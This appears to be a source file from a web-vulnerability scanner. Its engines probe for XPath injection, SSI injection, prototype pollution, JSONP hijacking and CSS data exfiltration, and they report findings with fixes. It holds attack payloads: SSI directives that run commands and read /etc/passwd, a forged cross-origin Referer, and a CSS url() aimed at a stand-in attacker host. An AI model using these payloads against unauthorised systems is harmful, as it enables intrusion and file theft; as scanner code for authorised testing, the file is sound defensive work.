# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/web_advanced_engines.py
"""
进阶 Web 注入引擎组（v104 新增）
XPathInjectionEngine / SSIInjectionEngine / PrototypePollutionEngine / JSONPHijackingEngine / CssExfiltrationEngine
设计原则：报错签名 + 布尔 A/B + 唯一 Token 回显，至少一段证据命中才判定，控制误报。
"""
import json
import re
import secrets
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from typing import Dict, List, Optional, Tuple

from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import async_get, async_post, build_attack_url
# Prototype pollution keyword (2026-11-08): Must exclude echo range before matching if same as payload template literal
# Otherwise, 'reflection' would be mistaken for 'pollution activation'.
_PROTO_HINTS = ("__proto__", "prototype", "[object Object]")

from vulnclaw.engines.base import (
    BaseEngine,
    enrich_finding,
    find_signature_outside_payload,
    is_likely_reflection,
)


# ============================================================
# XPathInjectionEngine
# ============================================================
import time  # 2026-11-16: monotonic deadline checks for lossless early-exit
class XPathInjectionEngine(BaseEngine):
    """XPath 注入检测引擎（XML/XPath 后端：Java/ASP.NET/PHP SimpleXML）"""

    name = "xpath_injection"
    description = "XPath 注入检测引擎（报错回显 + 布尔盲注）"

    priority_params = [
        "id", "user", "username", "name", "search", "q", "query", "key",
        "node", "path", "xml", "filter", "category", "type", "product",
        "select", "find", "term",
    ]

    payloads: List[Tuple[str, str]] = [
        ("' or '1'='1", "OR恒真-单引号"),
        ("' and '1'='1", "AND恒真-单引号"),
        ("' and '1'='2", "AND恒假-单引号"),
        ('" or "1"="1', "OR恒真-双引号"),
        ('" and "1"="2', "AND恒假-双引号"),
        ("' or 1=1 or '", "OR恒真-闭合"),
        ("'|//*|'", "联合节点遍历"),
        ("']|//*|x['", "闭合后节点遍历"),
        ("' or count(/*)=1 or '", "布尔-根节点计数"),
        ("a' or '1'='1", "字符串前缀闭合"),
        ("1 or 1=1", "数字型恒真"),
        ("-1 or 2-1", "数字型恒真2"),
    ]

    XPATH_ERROR_PATTERNS = [
        r"System\.Xml\.XPath", r"XPathException", r"javax\.xml\.xpath",
        r"SimpleXMLElement", r"Invalid XPath expression", r"xmlXPathEval",
        r"libxml", r"DOMXPath", r"XPath error", r"XPath query",
        r"Invalid expression", r"query evaluation", r"XPathEvaluator",
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        payloads = self.reorder_payloads_by_param(param, max_count=12)
        if not any(k in param.lower() for k in self.priority_params):
            payloads = payloads[:6]

        normal_text = self.get_normal_text(normal_resp) or ""
        normal_status = self.get_normal_status(normal_resp)

        # 2026-12-13 (R14-Batch I deadline determinism): mirror the EL three-layer
        # budget (ELInjectionEngine.check). Legacy criterion was bare wall-clock
        # (time.monotonic() >= deadline); its cutoff drifted across rounds with
        # bundle semaphore wait and QPS throttling. New criterion: a deterministic
        # attempt cap (settings.el_max_payload_attempts, shared with EL) decides
        # how many payloads run; the wall-clock deadline stays only as a fallback
        # and is quantized to 100ms buckets so identical inputs yield identical
        # cutoff points. The criterion actually used is recorded in the finding's
        # xpath_budget_criterion field.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline = kwargs.get('deadline')
        _deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _payload_idx, (payload, desc) in enumerate(payloads):
            if _attempt_cap > 0 and _payload_idx >= _attempt_cap:
                self.log_debug(
                    f"XPath budget exhausted deterministically ({param}): "
                    f"{_payload_idx}/{_attempt_cap} payloads attempted"
                )
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug(
                    f"XPath wall-clock budget exhausted (100ms-quantized, {param})"
                )
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single point exception must not interrupt main process
                self.log_debug(f"XPath 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str):
                continue
            text_lower = text.lower()
            for sig in self.XPATH_ERROR_PATTERNS:
                sig_lower = sig.lower()
                if sig_lower in text_lower and sig_lower not in normal_text.lower():
                    finding = {
                        'url': attack_url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'XPath注入-报错回显({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f'攻击响应出现 XPath 引擎错误特征: {sig}（基线响应无此特征）',
                        'status_code': status,
                        'recommendation': '使用参数化 XPath 查询（XMLQuery/占位符），过滤引号与路径表达式字符',
                        'xpath_budget_criterion': _budget_criterion,
                    }
                    return enrich_finding(finding)

        if normal_status == 200:
            ab = await self.ab_verify(
                url, param, "' and '1'='1", "' and '1'='2",
                parsed_query, session, normal_resp
            )
            if ab.get("verified"):
                if ab.get("status_a") == 200 and ab.get("status_b") == 200:
                    finding = {
                        'url': ab.get("url_a") or url,
                        'parameter': param,
                        'payload': "' and '1'='1 / ' and '1'='2",
                        'type': 'XPath注入-布尔盲注(A/B差异)',
                        'severity': 'Medium',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': ab.get("evidence", "A/B 响应差异"),
                        'recommendation': '使用参数化 XPath 查询，黑白名单校验输入',
                    }
                    return enrich_finding(finding)
                self.log_debug(f"XPath A/B 差异疑似噪音（状态码 {ab.get('status_a')}/{ab.get('status_b')}），放弃")
        return None


# ============================================================
# SSIInjectionEngine
# ============================================================
class SSIInjectionEngine(BaseEngine):
    """SSI（Server-Side Include）注入检测引擎"""

    name = "ssi_injection"
    description = "SSI 注入检测引擎（Token 报错回显 + DATE_LOCAL 回显 + /etc/passwd 包含）"

    priority_params = [
        "page", "file", "template", "tpl", "include", "name", "path",
        "lang", "dir", "view", "section", "load",
    ]

    payloads: List[Tuple[str, str]] = [
        ("<!--#exec cmd=\"id\"-->", "命令执行-id"),
        ("<!--#exec cmd=\"cat /etc/passwd\"-->", "命令执行-passwd"),
        ("<!--#include virtual=\"/etc/passwd\"-->", "文件包含-passwd"),
        ("<!--#include file=\"/etc/passwd\"-->", "文件包含-file"),
        ("<!--#echo var=\"DATE_LOCAL\"-->", "回显-DATE_LOCAL"),
        ("<!--#echo var=\"DOCUMENT_NAME\"-->", "回显-文档名"),
        ("<!--#printenv -->", "回显-环境变量"),
    ]

    UNIX_PASSWD_RE = re.compile(r"root:[x*]?:0:0:")
    DATE_LOCAL_RE = re.compile(
        r"\b(?:Mon|Tue|Wed|Thu|Fri|Sat|Sun)(?:day|sday|nesday|rsday|urday)?, "
        r"\d{2}-[A-Z][a-z]{2}-\d{4} \d{2}:\d{2}:\d{2}",
        re.I,
    )
    SSI_ERROR_RE = re.compile(
        r"\[an error occurred while processing this directive\]", re.I
    )

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-31 (8791 access control FN /api/ssi): Baseline self-proclamation section must be before `if not param`.
        # When endpoint has no parameters (`/api/ssi` is a bare GET), param is empty, original order would make this 'no parameter endpoint'
        normal_text = self.get_normal_text(normal_resp) or ""
        _n_status = (normal_resp[0] if isinstance(normal_resp, tuple)
                     else getattr(normal_resp, "status", 0))
        if _n_status >= 500 and self.SSI_ERROR_RE.search(normal_text):
            finding = {
                'url': url, 'parameter': param or '(无参数)', 'payload': '(基线自证·无注入)',
                'type': 'SSI注入-端点无条件解析SSI(基线报错)', 'severity': 'Medium',
                'engine_confidence': '中', 'confidence': 'medium',
                'evidence': ('基线响应（无注入，HTTP %s）已含 SSI 解析错误特征 '
                             '"[an error occurred while processing this directive]"，'
                             '说明服务端无条件解析 SSI 指令' % _n_status),
                'status_code': _n_status,
                'recommendation': '禁用 SSI 解析或严格过滤 SSI 指令语法',
            }
            return enrich_finding(finding)

        if not param:
            return None
        token = "vlcssi" + secrets.token_hex(4)

        token_payload = f"<!--#config errmsg=\"{token}\"--><!--#exec cmd=\"vlc_no_such_cmd_{token}\"-->"
        token_url = build_attack_url(url, param, token_payload, parsed_query)
        try:
            resp = await async_get(token_url, session=session, timeout=settings.timeout, no_retry=True)
            if resp is not None:
                status, text = resp[0], resp[1] or ""
                if (isinstance(text, str) and token in text and token not in normal_text
                        and find_signature_outside_payload(text, [token], token_payload)):
                    finding = {
                        'url': token_url,
                        'parameter': param,
                        'payload': token_payload,
                        'type': 'SSI注入-Token报错回显',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f'注入的 errmsg Token `{token}` 被服务器解析并回显（唯一Token三段式验证）',
                        'status_code': status,
                        'recommendation': '禁用/剥离用户输入中的 SSI 指令，或关闭 SSI 解析',
                    }
                    return enrich_finding(finding)
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single point exception must not interrupt main process
            self.log_debug(f"SSI Token 验证异常: {e}")

        payloads = self.reorder_payloads_by_param(param, max_count=7)
        # 2026-12-13 (R14-Batch I deadline determinism): mirror the EL three-layer
        # budget (ELInjectionEngine.check). Legacy criterion was bare wall-clock
        # (time.monotonic() >= deadline); its cutoff drifted across rounds with
        # bundle semaphore wait and QPS throttling. New criterion: a deterministic
        # attempt cap (settings.el_max_payload_attempts, shared with EL) decides
        # how many payloads run; the wall-clock deadline stays only as a fallback
        # and is quantized to 100ms buckets so identical inputs yield identical
        # cutoff points. The criterion actually used is recorded in the finding's
        # ssi_budget_criterion field.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline = kwargs.get('deadline')
        _deadline_quant = (
            None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
        )
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )
        for _payload_idx, (payload, desc) in enumerate(payloads):
            if _attempt_cap > 0 and _payload_idx >= _attempt_cap:
                self.log_debug(
                    f"SSI budget exhausted deterministically ({param}): "
                    f"{_payload_idx}/{_attempt_cap} payloads attempted"
                )
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug(
                    f"SSI wall-clock budget exhausted (100ms-quantized, {param})"
                )
                break
            attack_url = build_attack_url(url, param, payload, parsed_query)
            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                self.log_debug(f"SSI 检测异常 {param}: {e}")
                continue

            if not isinstance(text, str):
                continue

            if self.UNIX_PASSWD_RE.search(text) and not self.UNIX_PASSWD_RE.search(normal_text):
                finding = {
                    'url': attack_url, 'parameter': param, 'payload': payload,
                    'type': f'SSI注入-任意文件读取({desc})', 'severity': 'High',
                    'engine_confidence': '高', 'confidence': 'high',
                    'evidence': '攻击响应出现 Unix passwd 文件特征(root:x:0:0:)，基线响应无此特征',
                    'status_code': status,
                    'recommendation': '禁用 SSI 解析或严格过滤 SSI 指令语法',
                    'ssi_budget_criterion': _budget_criterion,
                }
                return enrich_finding(finding)

            if self.DATE_LOCAL_RE.search(text) and not self.DATE_LOCAL_RE.search(normal_text):
                finding = {
                    'url': attack_url, 'parameter': param, 'payload': payload,
                    'type': f'SSI注入-Date回显({desc})', 'severity': 'High',
                    'engine_confidence': '高', 'confidence': 'high',
                    'evidence': '响应出现 SSI DATE_LOCAL 格式回显，且基线响应无此特征',
                    'status_code': status,
                    'recommendation': '禁止将用户输入拼接进 SSI 模板',
                    'ssi_budget_criterion': _budget_criterion,
                }
                return enrich_finding(finding)

            if self.SSI_ERROR_RE.search(text) and not self.SSI_ERROR_RE.search(normal_text):
                finding = {
                    'url': attack_url, 'parameter': param, 'payload': payload,
                    'type': f'SSI注入-指令解析报错({desc})', 'severity': 'Medium',
                    'engine_confidence': '中', 'confidence': 'medium',
                    'evidence': '响应出现 SSI 解析错误特征 "[an error occurred while processing this directive]"',
                    'status_code': status,
                    'recommendation': '禁用 SSI 解析或过滤 SSI 指令',
                    'ssi_budget_criterion': _budget_criterion,
                }
                return enrich_finding(finding)
        return None


# ============================================================
# PrototypePollutionEngine
# ============================================================
class PrototypePollutionEngine(BaseEngine):
    """原型链污染检测引擎（Node/Express 优先；黑盒保守判定）

    说明：黑盒环境原型污染难以直接验证，本引擎采用保守策略——
    仅当注入键名携带的唯一 Token 被回显（且基线无）时上报，标注需人工复核。
    """

    name = "prototype_pollution"
    description = "原型链污染检测引擎（查询串 __proto__/constructor 向量，保守判定）"

    priority_params = [
        "config", "option", "settings", "setting", "filter", "query", "json",
        "data", "param", "params", "obj", "payload",
    ]

    payloads: List[Tuple[str, str]] = [
        ("__proto__[polluted]=vlcpp", "proto-polluted-数组"),
        ("__proto__.polluted=vlcpp", "proto-polluted-点号"),
        ("constructor[prototype][polluted]=vlcpp", "constructor-prototype"),
        ("constructor.prototype.polluted=vlcpp", "constructor-prototype-点号"),
        ("__proto__[polluted][0]=vlcpp", "proto-polluted-嵌套数组"),
        ("[__proto__][polluted]=vlcpp", "proto-方括号键"),
    ]

    json_payloads: List[Tuple[Dict, str]] = [
        ({"__proto__": {"polluted": "vlcpp"}}, "json-__proto__"),
        ({"constructor": {"prototype": {"polluted": "vlcpp"}}}, "json-constructor.prototype"),
        ({"__proto__": {"constructor": {"prototype": {"polluted": "vlcpp"}}}}, "json-deep"),
        ({"data": 1, "__proto__": {"polluted": "vlcpp"}}, "json-__proto__+字段"),
    ]

    def _build_query_url(self, url: str, param: str, key_payload: str, marker_value: str) -> str:
        """把 payload 模板中的 vlcpp 替换成唯一 marker 后写入查询串。"""
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        qs[param] = [key_payload.replace("vlcpp", marker_value)]
        new_query = urlencode(qs, doseq=True)
        return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        normal_text = self.get_normal_text(normal_resp) or ""
        marker = "vlc_polluted_" + secrets.token_hex(6)
        proto_hint = re.compile(r"(?:__proto__|prototype\s*[:=]|\[object Object\])", re.I)

        # 1) Query string vector (param-driven, retain the original conservative judgment)
        if param:
            # 2026-12-13 (R14-Batch I deadline determinism): mirror the EL three-layer
            # budget (ELInjectionEngine.check): deterministic attempt cap
            # (settings.el_max_payload_attempts, shared with EL) decides how many
            # payloads run; the wall-clock deadline stays only as a fallback and is
            # quantized to 100ms buckets. The criterion actually used is recorded
            # via the pp_budget_criterion field on findings from this loop.
            _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
            _deadline = kwargs.get('deadline')
            _deadline_quant = (
                None if _deadline is None else (float(_deadline) // 0.1 + 1.0) * 0.1
            )
            _budget_criterion = (
                f"attempt_cap[{_attempt_cap}]"
                if _attempt_cap > 0 else "deadline_quantized_100ms"
            )
            for _pp_idx, (template, desc) in enumerate(self.payloads):
                if _attempt_cap > 0 and _pp_idx >= _attempt_cap:
                    self.log_debug(
                        f"原型污染 budget exhausted deterministically ({param}): "
                        f"{_pp_idx}/{_attempt_cap} payloads attempted"
                    )
                    break
                if (_attempt_cap <= 0 and _deadline_quant is not None
                        and time.monotonic() >= _deadline_quant):
                    self.log_debug(f"原型污染 wall-clock budget exhausted (100ms-quantized, {param})")
                    break
                attack_url = self._build_query_url(url, param, template, marker)
                try:
                    resp = await async_get(attack_url, session=session, timeout=settings.timeout, no_retry=True)
                    if resp is None:
                        continue
                    status, text = resp[0], resp[1] or ""
                except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                    self.log_debug(f"原型污染检测异常 {param}: {e}")
                    continue

                if not isinstance(text, str):
                    continue
                if marker not in text or marker in normal_text:
                    continue
                # 2026-11-08 Incident group (70 items, prototype_pollution 8 items all non-reproducible):
                _sent_key = template.replace("vlcpp", marker)
                if is_likely_reflection(text, _sent_key):
                    self.log_debug(f"原型污染：响应只是 payload 回声，不计证据 {param}")
                    continue
                if find_signature_outside_payload(text, _PROTO_HINTS, _sent_key):
                    finding = self._make_finding(attack_url, param, f"{template}(value={marker})", desc, "Low", "low", status)
                    finding['pp_budget_criterion'] = _budget_criterion
                    verified = await self._verify_pollution(url, marker, normal_text, session, deadline=kwargs.get('deadline'))
                    if verified:
                        finding = self._upgrade(finding, verified)
                        fp = await self._detect_gadget_fingerprint(verified, session)
                        if fp:
                            finding = self._upgrade_gadget(finding, fp)
                    return enrich_finding(finding)

        for body_tmpl, desc in self.json_payloads:
            body = self._fill_marker(body_tmpl, marker)
            try:
                resp = await async_post(
                    url, json=body, headers={"Content-Type": "application/json"},
                    session=session, timeout=settings.timeout, no_retry=True,
                )
                status = resp[0] if resp else 0
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                self.log_debug(f"原型污染(JSON)检测异常: {e}")
                continue
            # JSON injection is difficult to directly echo in the response, relies on on-the-ground verification (second request to see if marker leaks)
            verified = await self._verify_pollution(url, marker, normal_text, session, deadline=kwargs.get('deadline'))
            if verified:
                finding = self._make_finding(url, param or "(json-body)", f"JSON {desc}(value={marker})", desc, "Medium", "medium", status)
                finding = self._upgrade(finding, verified)
                fp = await self._detect_gadget_fingerprint(verified, session)
                if fp:
                    finding = self._upgrade_gadget(finding, fp)
                return enrich_finding(finding)
        return None

    def _fill_marker(self, tmpl: Dict, marker: str) -> Dict:
        """把模板 JSON 中的 vlcpp 占位符替换为唯一 marker。"""
        return json.loads(json.dumps(tmpl).replace("vlcpp", marker))

    def _make_finding(self, url, param, payload, desc, severity, confidence, status) -> Dict:
        return {
            'url': url,
            'parameter': param,
            'payload': payload,
            'type': f'原型链污染-疑似({desc})',
            'severity': severity,
            'engine_confidence': '中' if severity in ('Low', 'Medium') else '高',
            'confidence': confidence,
            'evidence': f'注入键值 `{payload}` 触发原型链污染特征（黑盒局限，需人工/白盒复核）',
            'status_code': status,
            'recommendation': '对 JSON/查询解析后的对象做键名白名单过滤（拒绝 __proto__/constructor/prototype），并使用 Object.create(null) 存储',
        }

    def _upgrade(self, finding: Dict, verified_url: str) -> Dict:
        finding['severity'] = 'Medium'
        finding['engine_confidence'] = '高'
        finding['confidence'] = 'medium'
        finding['type'] = finding['type'].replace('疑似', '已验证')
        finding['evidence'] = (finding.get('evidence', '') +
            f'；落地验证：污染 marker 在后续请求 `{verified_url}` 响应中复现，'
            f'说明属性已通过原型链泄漏，污染成立可能性高')
        return finding

    async def _verify_pollution(self, url: str, marker: str, normal_text: str, session, deadline=None) -> Optional[str]:
        """落地验证（A6 核心补强）：注入后再次请求目标/常见 API 路径，
        若唯一 marker 出现在非基线响应中，说明污染属性已借原型链泄漏到后续响应（强证据）。
        无泄漏则返回 None，不误报。"""
        parsed = urlparse(url)
        origin = f"{parsed.scheme}://{parsed.netloc}"
        probes = [url, origin + "/api", origin + "/api/user", origin + "/api/me"]
        # 2026-12-13 (R14-Batch I deadline determinism): deterministic attempt cap
        # (settings.el_max_payload_attempts) as primary criterion; wall-clock
        # deadline kept as quantized-100ms fallback only.
        _attempt_cap = max(0, int(settings.el_max_payload_attempts or 0))
        _deadline_quant = (
            None if deadline is None else (float(deadline) // 0.1 + 1.0) * 0.1
        )
        for _pp_probe_idx, p in enumerate(probes):
            if _attempt_cap > 0 and _pp_probe_idx >= _attempt_cap:
                self.log_debug(
                    f"原型污染落地验证 budget exhausted deterministically: "
                    f"{_pp_probe_idx}/{_attempt_cap} probes attempted"
                )
                break
            if (_attempt_cap <= 0 and _deadline_quant is not None
                    and time.monotonic() >= _deadline_quant):
                self.log_debug("原型污染落地验证 wall-clock budget exhausted (100ms-quantized)")
                break
            try:
                resp = await async_get(p, session=session, timeout=settings.timeout, no_retry=True)
            except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                continue
            if not resp:
                continue
            text = resp[1] or ""
            if not isinstance(text, str):
                continue
            if marker in text and marker not in normal_text:
                _wa_headers = resp[2] if isinstance(resp, tuple) and len(resp) >= 3 else None
                try:
                    from vulnclaw.core.response_origin import classify_origin as _wa_origin_fn
                    _wa_origin = _wa_origin_fn(resp[0], text, _wa_headers)
                    if _wa_origin.source in ("edge", "generic_error"):
                        continue
                except ImportError as _wire_err:
                    logger.error(f"❌ response_origin 接线错误（不得静默降级）: {_wire_err}")
                except Exception as _run_err:
                    logger.debug(f"suppressed exception (response_origin 运行时异常，保守放行): {_run_err}")
                return p
        return None

    # Categorically loaded (can be updated by operation, no code changes required); the following built-in constants are only used as fallback when loading fails.
    _gadget_patterns_cache = None

    PP_VULNERABLE_FINGERPRINTS = [
        r"express",
        r"node\.js",
        r"\bkoa\b",
        r"lodash",
        r"\bjquery\b",
        r"\bhandlebars\b",
        r"\bmustache\b",
        r"\bvue\b",
        r"\bmongoose\b",
        r"\bmoment\b",
    ]

    def _load_gadget_fingerprints(self) -> List[str]:
        """从 payload_pool.yaml 的 pp_gadget_fingerprints 加载 gadget 指纹；
        加载失败/为空时回退内置 PP_VULNERABLE_FINGERPRINTS（fail-safe）。"""
        if self._gadget_patterns_cache is not None:
            return self._gadget_patterns_cache
        patterns: List[str] = []
        try:
            from vulnclaw.core.payload_pool import PayloadPool
            raw = PayloadPool.get_raw("pp_gadget_fingerprints") or {}
            for items in raw.values():
                if not isinstance(items, list):
                    continue
                for it in items:
                    if isinstance(it, dict) and it.get("pattern"):
                        patterns.append(str(it["pattern"]))
                    elif isinstance(it, str) and it.strip():
                        patterns.append(it.strip())
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            patterns = []
        if not patterns:
            patterns = list(self.PP_VULNERABLE_FINGERPRINTS)
        self._gadget_patterns_cache = patterns
        return patterns

    def _upgrade_gadget(self, finding: Dict, fingerprint: str) -> Dict:
        finding['severity'] = 'High'
        finding['engine_confidence'] = '高'
        finding['type'] = finding['type'].replace('已验证', '已验证(gadget链路)')
        finding['evidence'] = (finding.get('evidence', '') +
            f'；服务端指纹命中已知 PP-vulnerable 框架/库 `{fingerprint}`，存在可利用 gadget 链路（Node.js express/lodash<4.17.21/jQuery merge），建议立即升级依赖')
        return finding

    async def _detect_gadget_fingerprint(self, url: str, session) -> Optional[str]:
        try:
            resp = await async_get(url, session=session, timeout=settings.timeout, no_retry=True)
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            return None
        if not resp or len(resp) < 3:
            return None
        headers = resp[2] or {}
        blob = " ".join([
            str(headers.get("Server", "") or ""),
            str(headers.get("X-Powered-By", "") or ""),
        ]).lower()
        for pat in self._load_gadget_fingerprints():
            if re.search(pat, blob):
                return pat
        return None


# ============================================================
# JSONPHijackingEngine
# ============================================================
class JSONPHijackingEngine(BaseEngine):
    """JSONP 数据劫持检测引擎（scan 型）

    检测 JSONP 端点 + 返回数据敏感性，输出数据劫持风险。
    """

    name = "jsonp_hijacking"
    description = "JSONP 数据劫持检测引擎（Callback 反射 + 敏感字段分析）"

    SENSITIVE_KEY_RE = re.compile(
        r"(?:email|mail|phone|mobile|tel|password|passwd|secret|token|access_token|"
        r"id_card|idcard|identity|balance|money|salary|address|real_name|realname|"
        r"bank|credit|ssn|身份证|手机号|邮箱|密码|余额)",
        re.I,
    )

    MAX_BODY_PARSE = settings.http_body_parse_max_bytes

    @staticmethod
    def _append_param(url: str, key: str, value: str) -> str:
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        qs[key] = [value]
        new_query = urlencode(qs, doseq=True)
        return urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings: List[Dict] = []
        try:
            callback = "vlcjsp" + secrets.token_hex(4)
            for cb_key in ("callback", "jsonp"):
                probe_url = self._append_param(target, cb_key, callback)
                resp = await async_get(probe_url, session=session, timeout=settings.timeout, no_retry=True)
                if resp is None:
                    continue
                status, text = resp[0], resp[1] or ""
                if status != 200 or not isinstance(text, str):
                    continue
                stripped = text.lstrip()
                body = None
                prefix = f"{callback}("
                if stripped.startswith(prefix):
                    body = stripped[len(prefix):]
                elif stripped.startswith("/**/" + prefix):
                    body = stripped[len("/**/" + prefix):]
                else:
                    continue

                if body.rstrip().endswith((")", ");")):
                    body = body.rstrip()[:-1]

                sensitive = bool(self.SENSITIVE_KEY_RE.search(body[: self.MAX_BODY_PARSE]))
                evidence = f'端点以 Callback `{callback}` 回显 JSONP：`{stripped[:120]}`'

                if sensitive:
                    referer_checked = await self._probe_cross_origin_guard(
                        probe_url, callback, session
                    )
                    if referer_checked is True:
                        findings.append({
                            'url': probe_url,
                            'parameter': cb_key,
                            'payload': callback,
                            'type': 'JSONP数据劫持(无跨域校验/已确证)',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': (evidence + '；且带恶意跨域 Referer/Origin 请求仍返回含敏感字段的真实 JSONP，'
                                        '说明服务端未做跨域出处校验，可被任意第三方页面跨域读取'),
                            'recommendation': 'JSONP 接口必须校验 Referer/Origin 白名单，或改用 CORS + 凭证（SameSite）策略并移除敏感字段',
                        })
                    else:
                        findings.append({
                            'url': probe_url,
                            'parameter': cb_key,
                            'payload': callback,
                            'type': 'JSONP数据劫持风险(敏感数据,有出处校验)',
                            'severity': 'Medium',
                            'engine_confidence': '中',
                            'confidence': 'medium',
                            'evidence': evidence + '，且返回敏感字段；但带跨域出处请求已校验，请人工复核不受限面',
                            'recommendation': '确认 Referer/Origin 校验规则强度，如可被伪造则升级处置',
                        })
                else:
                    findings.append({
                        'url': probe_url,
                        'parameter': cb_key,
                        'payload': callback,
                        'type': 'JSONP端点存在(信息)',
                        'severity': 'Low',
                        'engine_confidence': '中',
                        'confidence': 'high',
                        'evidence': evidence + '，未检出敏感字段，请人工确认返回内容敏感性与 Referer 校验',
                        'recommendation': '确认 JSONP 返回内容是否敏感，如敏感则禁用 JSONP 或做 Referer 校验',
                    })
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug(f"[{self.name}] JSONP 检测异常: {e}")
        return findings

    async def _probe_cross_origin_guard(
        self, probe_url: str, callback: str, session
    ):
        """B11 深化：以恶意跨域 Referer + Origin 重新请求 JSONP 端点，判断是否做了出处校验。

        返回三种分类：
        - True  跨域请求仍返回真实 JSONP（未校验）-> 数据劫持确证
        - False 跨域请求被校验拦截/改写（403/错误/不含 callback）-> 有出处校验
        - None  探测异常或无法判定
        """
        evil_ref = "https://evil-vlccsp.example.com/"
        evil_origin = "https://evil-vlccsp.example.com"
        try:
            resp = await async_get(
                probe_url, headers={"Referer": evil_ref, "Origin": evil_origin},
                session=session, timeout=settings.timeout, no_retry=True,
            )
            if resp is None:
                return None
            status, text = resp[0], resp[1] or ""
            if not isinstance(text, str):
                return None
            if status in (403, 401, 451):
                return False
            stripped = text.lstrip()
            if f"{callback}(" in stripped:
                return True
            if self.SENSITIVE_KEY_RE.search(text[: self.MAX_BODY_PARSE]):
                return True
            low = text.lower()
            if any(k in low for k in ("forbidden", "invalid referer", "invalid origin",
                                      "not allowed", "access denied", "csrf")):
                return False
            return None
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug(f"[{self.name}] 跨域校验探测异常: {e}")
            return None

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        return None


# ============================================================
# CssExfiltrationEngine
# ============================================================
class CssExfiltrationEngine(BaseEngine):
    """CSS Exfiltration 探测引擎（CSS 值上下文反射 / CSS 数据外泄风险）

    背景：页面把用户可控输入反射进 CSS 值上下文（style 属性、内联 <style>、
    CSS url() 位置、CSS class 名），攻击者注入
    `background-image:url(http://attacker/token)` 或 `@import url(...)`，
    浏览器会把敏感数据随 CSS URL 请求外泄到攻击者域。

    服务端探测视角（离线可测、fail-closed 低误报）：
    - 构造含唯一 12 位 Token 的 CSS 值载荷（style 属性注入 + background-image url()）；
    - 判定必须具备确定性证据：
        1) 响应文本中出现该唯一 Token（基线无）；
        2) 且 Token 落在真实的 CSS 值上下文中（style 属性 / url() / <style> 块）。
    普通 HTML 文本回显（非 CSS 上下文）绝不误报。
    """

    name = "css_exfiltration"
    description = "CSS 外泄探测引擎（CSS 值上下文反射 → data exfiltration 风险）"

    def _build_payload(self, token: str) -> str:
        return f'vlcx" style="background-image:url(https://x.attacker.vlc/{token})'

    def _css_context(self, token: str, text: str) -> Optional[str]:
        """判断 Token 是否落在真实 CSS 值上下文中（命中任一即返回上下文名，否则 None）。"""
        tok = re.escape(token)
        if re.search(r'url\(\s*["\']?\s*[^)]*' + tok, text, re.I):
            return "url() 值上下文"
        if re.search(r'style\s*=\s*["\'][^"\']*' + tok, text, re.I):
            return "style 属性上下文"
        if re.search(r'<style\b[^>]*>[^<]*' + tok, text, re.I | re.S):
            return "<style> 块上下文"
        return None


